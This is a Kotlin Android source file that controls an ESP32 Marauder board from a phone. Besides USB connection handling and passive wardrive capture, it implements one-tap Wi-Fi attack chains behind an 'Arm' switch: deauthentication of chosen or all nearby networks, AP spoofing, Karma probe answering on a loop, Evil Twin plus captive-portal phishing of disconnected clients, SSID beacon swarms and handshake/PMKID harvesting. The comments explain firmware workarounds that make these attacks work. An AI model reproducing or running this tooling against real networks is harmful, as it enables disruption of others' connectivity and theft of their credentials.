package com.hunt.app

import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.hardware.usb.UsbDevice
import android.hardware.usb.UsbManager
import android.os.Build
import com.hunt.core.marauder.EspBleCapture
import com.hunt.core.marauder.EspCaptureMode
import com.hunt.core.marauder.EspWifiCapture
import com.hunt.core.marauder.MarCmd
import com.hunt.core.marauder.MarauderCommands
import com.hunt.core.marauder.MarauderBridge
import com.hunt.core.marauder.MarauderEvent
import com.hunt.core.marauder.MarauderSession
import com.hunt.core.marauder.MarauderStatus
import com.hunt.core.marauder.MarPhase
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.launch
import kotlinx.coroutines.flow.MutableStateFlow

/**
 * Owns the connection to an ESP32 Marauder board for the ESP tab: finds the CH340 over USB, runs the
 * [MarauderSession] read loop on its own thread, publishes status + a rolling console, and feeds the parsed
 * Wi-Fi / Bluetooth / attack events into Hunt's engine through [MarauderBridge].
 *
 * Receive scans feed the engine; TX attacks are gated by the tab's Arm switch ([MarauderSession.setArmed]).
 */
object Esp {
    val status = MutableStateFlow(MarauderStatus())
    /** Last ~300 console lines (raw CLI echo + decoded events), newest last. */
    val console = MutableStateFlow<List<String>>(emptyList())
    /** Devices the board is currently seeing, grouped for the tab's live list. */
    val sightings = MutableStateFlow<List<com.hunt.core.engine.RadioSighting>>(emptyList())
    /** Passive wardrive capture mode started automatically once the ESP32 is ready (yields to manual ESP tab actions). */
    val captureMode = MutableStateFlow(EspCaptureMode.WIFI)

    private val bridge = MarauderBridge()
    private val txScope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
    @Volatile private var session: MarauderSession? = null
    @Volatile private var port: Ch34x? = null
    @Volatile private var thread: Thread? = null
    @Volatile private var s0: MarauderSession? = null
    @Volatile private var infoAsked = false
    @Volatile private var autoCaptureStarted = false
    @Volatile private var manualOverride = false
    @Volatile private var readyAtMs = 0L
    @Volatile private var appCtx: Context? = null
    @Volatile var present = false; private set

    private val lines = ArrayDeque<String>()
    private const val ACTION_PERMISSION = "com.hunt.app.USB_PERMISSION_ESP"
    @Volatile private var receiverRegistered = false

    fun armed() = status.value.armed
    fun setArmed(on: Boolean) { session?.setArmed(on) }

    /** True when a CH340/Marauder board is plugged in (whether or not we have permission yet). */
    fun devicePresent(usb: UsbManager) = usb.deviceList.values.any { Ch34x.isCh34x(it) }

    /** Granting USB permission fires this; it re-runs connect so the user doesn't have to tap Connect twice. */
    private val permReceiver = object : BroadcastReceiver() {
        override fun onReceive(c: Context, i: Intent) {
            if (i.action != ACTION_PERMISSION) return
            val granted = i.getBooleanExtra(UsbManager.EXTRA_PERMISSION_GRANTED, false)
            if (granted) { push("ESP permission granted — connecting…"); connect(c.applicationContext) }
            else push("ESP permission denied")
        }
    }

    private fun ensureReceiver(ctx: Context) {
        if (receiverRegistered) return
        val f = IntentFilter(ACTION_PERMISSION)
        if (Build.VERSION.SDK_INT >= 33) ctx.applicationContext.registerReceiver(permReceiver, f, Context.RECEIVER_EXPORTED)
        else @Suppress("UnspecifiedRegisterReceiverFlag") ctx.applicationContext.registerReceiver(permReceiver, f)
        receiverRegistered = true
    }

    /** Connect (request USB permission if needed). Safe to call repeatedly; auto-retries via the receiver. */
    fun connect(ctx: Context) {
        appCtx = ctx.applicationContext
        if (session != null) return
        ensureReceiver(ctx)
        val usb = ctx.getSystemService(Context.USB_SERVICE) as UsbManager
        val dev = usb.deviceList.values.firstOrNull { Ch34x.isCh34x(it) } ?: run { present = false; push("No ESP board on USB — plug it in via OTG"); return }
        present = true
        if (!usb.hasPermission(dev)) {
            val flags = if (Build.VERSION.SDK_INT >= 31) PendingIntent.FLAG_MUTABLE else 0
            val pi = PendingIntent.getBroadcast(ctx.applicationContext, 7, Intent(ACTION_PERMISSION).setPackage(ctx.packageName), flags)
            usb.requestPermission(dev, pi); push("Tap Allow to use the ESP board"); return
        }
        push("ESP: opening ${dev.deviceName} VID=${"%04X".format(dev.vendorId)} PID=${"%04X".format(dev.productId)} ifaces=${dev.interfaceCount}")
        val p = Ch34x(usb, dev)
        if (!p.open()) { push("ESP: could not open CH340 (claim/endpoint failed)"); return }
        port = p
        val s = MarauderSession(p,
            onEvent = { bridge.ingest(it); EspTargets.ingest(it); EspPhish.ingest(it); EspDefense.ingest(it); EspEvidence.onEvent(it) },
            onStatus = { st ->
                val was = status.value.phase
                status.value = st
                // Once the board is up and talking, ask it who it is — but only once, and never during boot.
                if (st.phase >= MarPhase.READY && was < MarPhase.READY && !infoAsked) {
                    infoAsked = true
                    readyAtMs = System.currentTimeMillis()
                    s0?.run(com.hunt.core.marauder.MarauderCommands.byId.getValue("info"))
                } else if (st.phase >= MarPhase.READY && readyAtMs == 0L) {
                    readyAtMs = System.currentTimeMillis()
                }
            },
            onRaw = { push(it) })
        s0 = s
        session = s
        autoCaptureStarted = false
        manualOverride = false
        readyAtMs = 0L
        s.start()
        EspEvidence.sessionStart()
        push("ESP connected — listening for the board to boot…")
        thread = Thread({
            val sess = s
            val info = com.hunt.core.marauder.MarauderCommands.byId.getValue("info")
            val startedAt = System.currentTimeMillis()
            var lastAsk = 0L
            var asks = 0
            while (session === sess) {
                sess.pump()
                sightings.value = bridge.sightings()
                val now = System.currentTimeMillis()
                // Auto-start passive wardrive capture ~1.5 s after board is READY (after `info` finishes),
                // unless the user already launched a manual command or turned capture to Manual/OFF.
                if (!autoCaptureStarted && !manualOverride && !EspDefense.watching.value &&
                    sess.status.phase == MarPhase.READY && sess.status.runningCmd == null &&
                    readyAtMs > 0L && now - readyAtMs > 1500
                ) {
                    autoCaptureStarted = true
                    val mode = captureMode.value
                    mode.cmdId?.let { id ->
                        MarauderCommands.byId[id]?.let { cmd ->
                            push("Wardrive capture (${mode.label}): starting ${cmd.token}")
                            if (cmd.id in setOf("scanap", "scanall", "sniffbeacon")) EspTargets.clear()
                            sess.run(cmd)
                        }
                    }
                }
                // Opening the port resets the ESP; give it ~3 s to boot, then ask who it is to provoke a reply
                // (an already-idle board stays silent until asked). Keep re-asking every ~4 s until it answers.
                if (sess.status.phase < MarPhase.READY && now - startedAt > 3000 && now - lastAsk > 4000) {
                    lastAsk = now; asks++; infoAsked = true; sess.run(info)
                    // Self-heal a hung board: after a few asks with ZERO bytes ever received, the board has crashed
                    // (usually a low-battery brownout — it runs off the phone). Pulse EN to reboot it; give it time.
                    if (sess.lastRxMs == 0L && (asks == 3 || asks == 6)) {
                        push("board silent — rebooting it (EN pulse). If this repeats, charge the phone & replug.")
                        runCatching { port?.resetEsp() }
                        lastAsk = now + 2500    // let it boot before the next ask
                    }
                    // Still dead after ~30 s and several resets → full re-open as a last resort.
                    if (sess.lastRxMs == 0L && asks >= 8) {
                        push("board not recovering — re-opening USB. Charge the phone and replug the board.")
                        val c = appCtx
                        if (c != null) { Thread { disconnect(); Thread.sleep(800); connect(c) }.apply { isDaemon = true }.start(); break }
                    }
                }
                try { Thread.sleep(40) } catch (e: InterruptedException) { break }
            }
        }, "esp-pump").apply { isDaemon = true; start() }
    }

    fun disconnect(reason: String = "ESP disconnected") {
        val s = session; session = null
        runCatching { s?.stop() }
        thread?.interrupt(); thread = null
        s0 = null; infoAsked = false; autoCaptureStarted = false; manualOverride = false; readyAtMs = 0L
        runCatching { port?.close() }; port = null
        bridge.clear(); sightings.value = emptyList(); EspTargets.clear(); EspDefense.reset()
        status.value = MarauderStatus()
        push(reason)
    }

    /** Switch the passive wardrive capture mode; immediately applies if the ESP32 is connected and ready. */
    fun setCaptureMode(mode: EspCaptureMode) {
        captureMode.value = mode
        manualOverride = false
        val s = session ?: return
        if (s.status.phase < MarPhase.READY) { autoCaptureStarted = false; return }
        if (EspDefense.watching.value) EspDefense.stopWatch()
        if (s.status.runningCmd != null) s.stopScan()
        val id = mode.cmdId
        if (id == null) {
            autoCaptureStarted = true
            push("ESP capture: manual mode")
            return
        }
        val cmd = MarauderCommands.byId[id] ?: return
        autoCaptureStarted = true
        if (cmd.id in setOf("scanap", "scanall", "sniffbeacon")) EspTargets.clear()
        s.run(cmd)
        push("Wardrive capture (${mode.label}): ${cmd.token}")
    }

    /** Run a catalogued command (TX blocked unless armed). Returns the CLI line, or null if blocked. */
    fun run(cmd: MarCmd, values: Map<String, String> = emptyMap()): String? {
        manualOverride = true
        // A fresh AP scan clears the board's list ("Clearing APs…"); mirror that in our TARGETS view so indexes align.
        if (cmd.id in setOf("scanap", "scanall", "sniffbeacon")) EspTargets.clear()
        // A fresh probe sniff restarts the board's probe list; reset ours so karma indexes line up.
        if (cmd.id == "sniffprobe") EspTargets.clearProbes()
        return session?.run(cmd, values)
    }
    fun stopScan() { manualOverride = true; session?.stopScan(); EspPhish.stoppedPortal() }
    fun sendRaw(line: String): Boolean = session?.sendRaw(line) ?: false

    /**
     * Run an attack against the currently-selected APs: select them on the board by index, then fire the attack.
     * TX-gated (needs Arm). Returns false if not armed or nothing is selected (when the attack needs a target).
     */
    fun runAttack(attack: MarCmd, values: Map<String, String> = emptyMap()): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        // NOTE: do NOT stopscan here — on this firmware `stopscan` empties the scanned AP list, which the
        // selection/index-based attacks (deauth, spoof) need. The board switches out of scan mode on its own.
        if (attack.needsSelection) {
            val idx = EspTargets.selectedApIndexes()
            if (idx.isEmpty()) return false
            s.sendRaw("select -a " + idx.joinToString(","))
        }
        return s.run(attack, values) != null
    }

    /**
     * Spoof (clone + transmit as) the single AP selected on the TARGETS tab. `spoofat -t <index>` takes the board's
     * AP-list index, so we read it from the selection rather than a typed number. Returns false if not armed or the
     * selection isn't exactly one AP.
     */
    fun runSpoofAp(): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        val sel = EspTargets.aps.value.filter { it.selected }
        if (sel.size != 1) return false
        val ssid = sel.first().ssid
        if (ssid.isBlank()) return false   // hidden AP has no name to broadcast
        // `spoofat` can't clone the BSSID on this ESP ("Failed to set AP MAC | 0x3005") so it broadcasts nothing.
        // Broadcast a same-name twin via the beacon path (the one Rickroll uses, which works): seed the SSID list
        // with just this name, then beacon it.
        s.sendRaw("clearlist -s")
        s.sendRaw("ssid -a -n $ssid")
        val cmd = MarauderCommands.byId["attack_beacon"] ?: return false
        return s.run(cmd, mapOf("" to "-l")) != null
    }

    /**
     * Karma: answer the probe request at [probeIndex] (from the TARGETS probe list) and become that network.
     * `karma -p <index>` indexes the board's probe list, which is why a sniffprobe run must come first. TX-gated.
     */
    fun runKarma(probeIndex: Int): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        val cmd = MarauderCommands.byId["karma"] ?: return false
        return s.run(cmd, mapOf("-p" to probeIndex.toString())) != null
    }

    /**
     * One-tap evil-twin: deauth the selected AP for [deauthMs] to knock clients off, then switch to spoofing it so
     * they reconnect to our clone. One ESP can't do both at once, so it's a timed hand-off; no `stopscan` between
     * (that would clear the board's AP list and make spoofat out-of-range). TX-gated; needs exactly one AP selected.
     */
    fun runDeauthThenSpoof(deauthMs: Long = 6000): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        val sel = EspTargets.selectedApIndexes()
        if (sel.size != 1) return false
        val ap = EspTargets.aps.value.filter { it.selected }.singleOrNull() ?: return false
        val idx = sel.first()
        val ssid = ap.ssid
        if (ssid.isBlank()) { push("Deauth→Spoof needs a NAMED AP (hidden networks have no SSID to clone)"); return false }
        txScope.launch {
            // 1) Deauth the real AP to knock its clients off.
            s.sendRaw("select -a $idx")
            push("Deauth→Spoof: deauthing $ssid for ${deauthMs / 1000}s…")
            MarauderCommands.byId["attack_deauth"]?.let { s.run(it, emptyMap()) }
            kotlinx.coroutines.delay(deauthMs)
            // 2) CLEANLY exit the deauth attack before switching modes. Without this the board often stays in
            //    deauth and silently ignores the beacon command — the usual reason the twin never came up.
            s.stopScan()
            kotlinx.coroutines.delay(500)
            // 3) Bring up the same-name twin on the beacon path (spoofat's MAC-clone fails 0x3005 on this ESP).
            s.sendRaw("clearlist -s")
            s.sendRaw("ssid -a -n $ssid")
            kotlinx.coroutines.delay(200)
            val ok = MarauderCommands.byId["attack_beacon"]?.let { s.run(it, mapOf("" to "-l")) } != null
            push(if (ok) "Deauth→Spoof: broadcasting twin “$ssid”. One radio can't deauth + twin at once — re-run to re-kick." else "Deauth→Spoof: twin failed to start")
        }
        return true
    }

    /** One-tap karma: answer the strongest named probe we've seen. Returns false if none are available. */
    fun runKarmaStrongest(): Boolean {
        val best = EspTargets.probes.value.filter { it.ssid.isNotBlank() }.maxByOrNull { it.rssi } ?: return false
        return runKarma(best.idx)
    }

    /**
     * Launch an evil portal that actually broadcasts: seed the SSID list with [apName] so the AP has an ESSID,
     * then start the portal (optionally serving [htmlFile] from SD). TX-gated. Returns false if not armed.
     */
    fun runEvilPortal(apName: String, htmlInline: String, htmlFile: String = ""): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        // Seed the SSID list (ESSID source) then push the page over serial (no SD needed), then start.
        for (line in MarauderCommands.evilPortalStart(apName, htmlInline, htmlFile).dropLast(1)) s.sendRaw(line)
        val cmd = MarauderCommands.byId["evilportal"] ?: return false
        val vals = if (htmlFile.isNotBlank()) mapOf("-w" to htmlFile.trim()) else emptyMap()
        s.run(cmd, vals) ?: return false
        EspPhish.startedPortal(apName.ifBlank { "portal" })
        return true
    }

    /**
     * Karma → Evil Portal chain: broadcast the captive portal under the name of the strongest network a nearby device
     * is probing for (from the sniffprobe list), so a device that trusts that name auto-joins and lands on the page.
     * Run Sniff probe requests first. Returns false if not armed or no named probe is available.
     */
    fun runKarmaPortal(htmlInline: String): Boolean {
        val best = EspTargets.probes.value.filter { it.ssid.isNotBlank() }.maxByOrNull { it.rssi } ?: return false
        return runEvilPortal(best.ssid, htmlInline)
    }

    // ---------------- advanced campaigns (orchestrated chains on real commands) ----------------

    /** True while the Auto-Karma loop is running (drives the ATTACK tab toggle). */
    val autoKarma = MutableStateFlow(false)

    /**
     * Evil Twin + Portal: deauth the one selected AP, then bring up a same-name OPEN AP serving [htmlInline] as a
     * captive portal, so knocked-off clients reconnect to the twin and hit the login page. One radio, so it's a
     * timed hand-off (deauth → twin+portal). TX-gated; needs exactly one named AP selected.
     */
    fun runEvilTwinPortal(htmlInline: String, deauthMs: Long = 5000): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        val sel = EspTargets.selectedApIndexes()
        val ap = EspTargets.aps.value.filter { it.selected }.singleOrNull()
        if (sel.size != 1 || ap == null) { push("Evil Twin + Portal needs exactly one AP selected on TARGETS"); return false }
        if (ap.ssid.isBlank()) { push("Evil Twin + Portal needs a NAMED AP (hidden has no SSID)"); return false }
        val idx = sel.first()
        txScope.launch {
            s.sendRaw("select -a $idx")
            push("Evil Twin: deauthing ${ap.ssid} for ${deauthMs / 1000}s…")
            MarauderCommands.byId["attack_deauth"]?.let { s.run(it, emptyMap()) }
            kotlinx.coroutines.delay(deauthMs)
            s.stopScan(); kotlinx.coroutines.delay(500)
            // Seed the ESSID + push the page over serial, then start the portal (reuses the no-SD path).
            for (line in MarauderCommands.evilPortalStart(ap.ssid, htmlInline).dropLast(1)) s.sendRaw(line)
            kotlinx.coroutines.delay(200)
            val ok = MarauderCommands.byId["evilportal"]?.let { s.run(it, emptyMap()) } != null
            if (ok) { EspPhish.startedPortal(ap.ssid); push("Evil Twin + Portal live as “${ap.ssid}”") }
            else push("Evil Twin: portal failed to start")
        }
        return true
    }

    /**
     * Auto-Karma (PineAP-style): on a loop, sniff probe requests for a few seconds, then answer the strongest named
     * probe with `karma`. Approximates the Pineapple "answer everything nearby devices ask for" on one radio. TX-gated.
     */
    fun startAutoKarma(): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        if (autoKarma.value) return true
        autoKarma.value = true
        push("Auto-Karma: watching probes and answering the strongest named one, on a loop.")
        txScope.launch {
            try {
                while (autoKarma.value && session === s) {
                    EspTargets.clearProbes()
                    MarauderCommands.byId["sniffprobe"]?.let { s.run(it) }
                    kotlinx.coroutines.delay(6000)
                    s.stopScan(); kotlinx.coroutines.delay(300)
                    val best = EspTargets.probes.value.filter { it.ssid.isNotBlank() }.maxByOrNull { it.rssi }
                    if (best != null) {
                        push("Auto-Karma: answering “${best.ssid}” (${best.rssi} dBm)")
                        MarauderCommands.byId["karma"]?.let { s.run(it, mapOf("-p" to best.idx.toString())) }
                        kotlinx.coroutines.delay(12000)
                        s.stopScan(); kotlinx.coroutines.delay(300)
                    } else kotlinx.coroutines.delay(800)
                }
            } finally { autoKarma.value = false; push("Auto-Karma stopped") }
        }
        return true
    }
    fun stopAutoKarma() { autoKarma.value = false; session?.stopScan() }

    /**
     * SSID Pool Swarm: load a pool of commonly-trusted network names into the SSID list and beacon them as fake APs
     * (the Pineapple "SSID pool"). Capped so the board's list stays healthy. TX-gated.
     */
    fun runBeaconSwarm(names: List<String>): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        if (names.isEmpty()) return false
        s.stopScan();
        s.sendRaw("clearlist -s")
        for (n in names.take(30)) s.sendRaw("ssid -a -n $n")
        val ok = MarauderCommands.byId["attack_beacon"]?.let { s.run(it, mapOf("" to "-l")) } != null
        push(if (ok) "SSID Pool Swarm: beaconing ${names.take(30).size} names" else "SSID swarm failed to start")
        return ok
    }

    /** Deauth every scanned AP (whole-area disruption test). TX-gated. */
    fun runDeauthAll(): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        if (EspTargets.aps.value.isEmpty()) { push("Deauth sweep: scan APs first"); return false }
        s.sendRaw("select -a all")
        val ok = MarauderCommands.byId["attack_deauth"]?.let { s.run(it, emptyMap()) } != null
        push(if (ok) "Deauth sweep: all scanned APs" else "Deauth sweep failed")
        return ok
    }

    /** Targeted deauth of the selected client station(s). TX-gated; needs at least one station selected. */
    fun runDeauthStation(): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        val idx = EspTargets.selectedStaIndexes()
        if (idx.isEmpty()) { push("Deauth station: select a station on TARGETS first"); return false }
        s.sendRaw("select -c " + idx.joinToString(","))
        val ok = MarauderCommands.byId["attack_deauth"]?.let { s.run(it, emptyMap()) } != null
        push(if (ok) "Deauth station: ${idx.size} target(s)" else "Deauth station failed")
        return ok
    }

    /** Handshake / PMKID harvest: sniffpmkid with deauth + channel loop (real command). TX-gated. */
    fun runHandshakeHarvest(): Boolean {
        val s = session ?: return false
        if (!status.value.armed) return false
        return s.run(MarauderCommands.byId.getValue("handshake_harvest")) != null
    }

    /** For the engine & map bridge: attack findings, sightings, rich wardrive captures, and optional ESP GPS. */
    fun drainAlerts() = bridge.drainAlerts()
    fun engineSightings() = bridge.sightings()
    fun recentWifi(): List<EspWifiCapture> = bridge.recentWifi()
    fun recentBle(): List<EspBleCapture> = bridge.recentBle()
    fun espGps() = bridge.espGps()
    fun totalWifiSeen() = bridge.totalWifiSeen
    fun totalBleSeen() = bridge.totalBleSeen
    fun isActive() = session != null
    fun connected() = session != null && status.value.phase >= MarPhase.READY

    /** Clear the live console view (does not touch the evidence log). */
    fun clearConsole() { synchronized(lines) { lines.clear(); console.value = emptyList() } }

    private fun push(line: String) {
        android.util.Log.d("HuntESP", line)
        if (line.startsWith("> ")) EspEvidence.logCommand(line.removePrefix("> "))
        synchronized(lines) {
            lines.addLast(line)
            while (lines.size > 300) lines.removeFirst()
            console.value = lines.toList()
        }
    }
}

private operator fun MarPhase.compareTo(o: MarPhase) = ordinal - o.ordinal
